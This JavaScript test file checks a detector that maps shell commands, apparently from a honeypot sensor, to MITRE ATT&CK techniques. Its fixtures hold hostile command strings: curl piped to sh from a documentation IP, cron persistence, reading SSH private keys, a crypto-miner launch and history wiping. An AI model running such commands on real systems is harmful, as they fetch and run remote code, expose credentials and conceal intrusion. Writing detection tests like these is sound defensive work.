import { test } from 'node:test';
import assert from 'node:assert/strict';
import { techniquesFor, SESSION, tacticTally, TACTICS } from '../src/scripts/shell-attack.js';

const ids = (c) => techniquesFor(c).map((t) => t.id);

// Vetores da tabela "Command → ATT&CK mapping" do sensor, incluindo as
// exclusões que ela escreve por extenso.
test('techniquesFor: cada padrão dá a técnica que o sensor lhe dá', () => {
  assert.deepEqual(ids('uname'), ['T1082']);
  assert.deepEqual(ids('uname -a'), ['T1082']);
  assert.deepEqual(ids('cat /proc/meminfo'), ['T1082']);
  assert.deepEqual(ids('whoami'), ['T1033']);
  assert.deepEqual(ids('cd /tmp; id'), ['T1033']);
  assert.deepEqual(ids('wget http://203.0.113.7/x.sh'), ['T1105']);
  assert.deepEqual(ids('curl -s http://203.0.113.7/k | sh'), ['T1105', 'T1059.004']);
  for (const m of ['+x', 'u+x', '755', '777', '700', '4755']) assert.deepEqual(ids(`chmod ${m} x`), ['T1222.002'], m);
  assert.deepEqual(ids('(crontab -l; echo "* * * * * x") | crontab -'), ['T1053.003']);
  assert.deepEqual(ids('crontab /tmp/c'), ['T1053.003']);
  assert.deepEqual(ids('echo x > /etc/cron.d/x'), ['T1053.003']);
  assert.deepEqual(ids('cat ~/.ssh/id_rsa'), ['T1552.004']);
  assert.deepEqual(ids('base64 ~/.ssh/id_ed25519'), ['T1552.004']);
  assert.deepEqual(ids('./xmrig -o stratum+tcp://203.0.113.9:3333'), ['T1496']);
  for (const c of ['history -c', 'unset HISTFILE', 'export HISTSIZE=0', 'rm -f ~/.bash_history', '> ~/.bash_history']) {
    assert.deepEqual(ids(c), ['T1070.003'], c);
  }
});

test('techniquesFor: as exclusões do sensor — e sem padrão, nenhuma técnica', () => {
  for (const c of ['chmod 644 x', 'chmod 600 ~/.ssh/id_rsa', 'chmod +r x', 'crontab -l', 'crontab -r',
    'cat ~/.bash_history', 'echo x >> ~/.bash_history', 'pkill xmrig', 'ssh-keygen -f ~/.ssh/id_rsa',
    'cat ~/.ssh/id_rsa.pub', 'grep id file', 'ls -la', 'cd /tmp; ls -la', 'cat README', 'wget --help',
    'curl localhost', 'echo hi | shasum', 'echo history', '', null]) {
    assert.deepEqual(ids(c), [], String(c));
  }
});

test('SESSION: cada comando com técnicas tem-nas; o da exploração não tem nenhuma', () => {
  const none = SESSION.filter((c) => ids(c).length === 0);
  assert.deepEqual(none, ['cd /tmp; ls -la']);
  // Só endereços de documentação (RFC 5737).
  for (const c of SESSION) for (const ip of c.match(/\d+\.\d+\.\d+\.\d+/g) ?? []) assert.match(ip, /^203\.0\.113\./);
});

test('tacticTally: a sessão acende 7 táticas, sem técnicas repetidas', () => {
  const t = tacticTally(SESSION);
  assert.deepEqual(t.map((x) => x.id), TACTICS.map((x) => x.id));
  assert.ok(t.every((x) => x.techniques.length > 0));
  assert.deepEqual(t.find((x) => x.id === 'TA0007').techniques, ['T1033', 'T1082']);
  assert.deepEqual(t.find((x) => x.id === 'TA0005').techniques, ['T1222.002', 'T1070.003']);
});
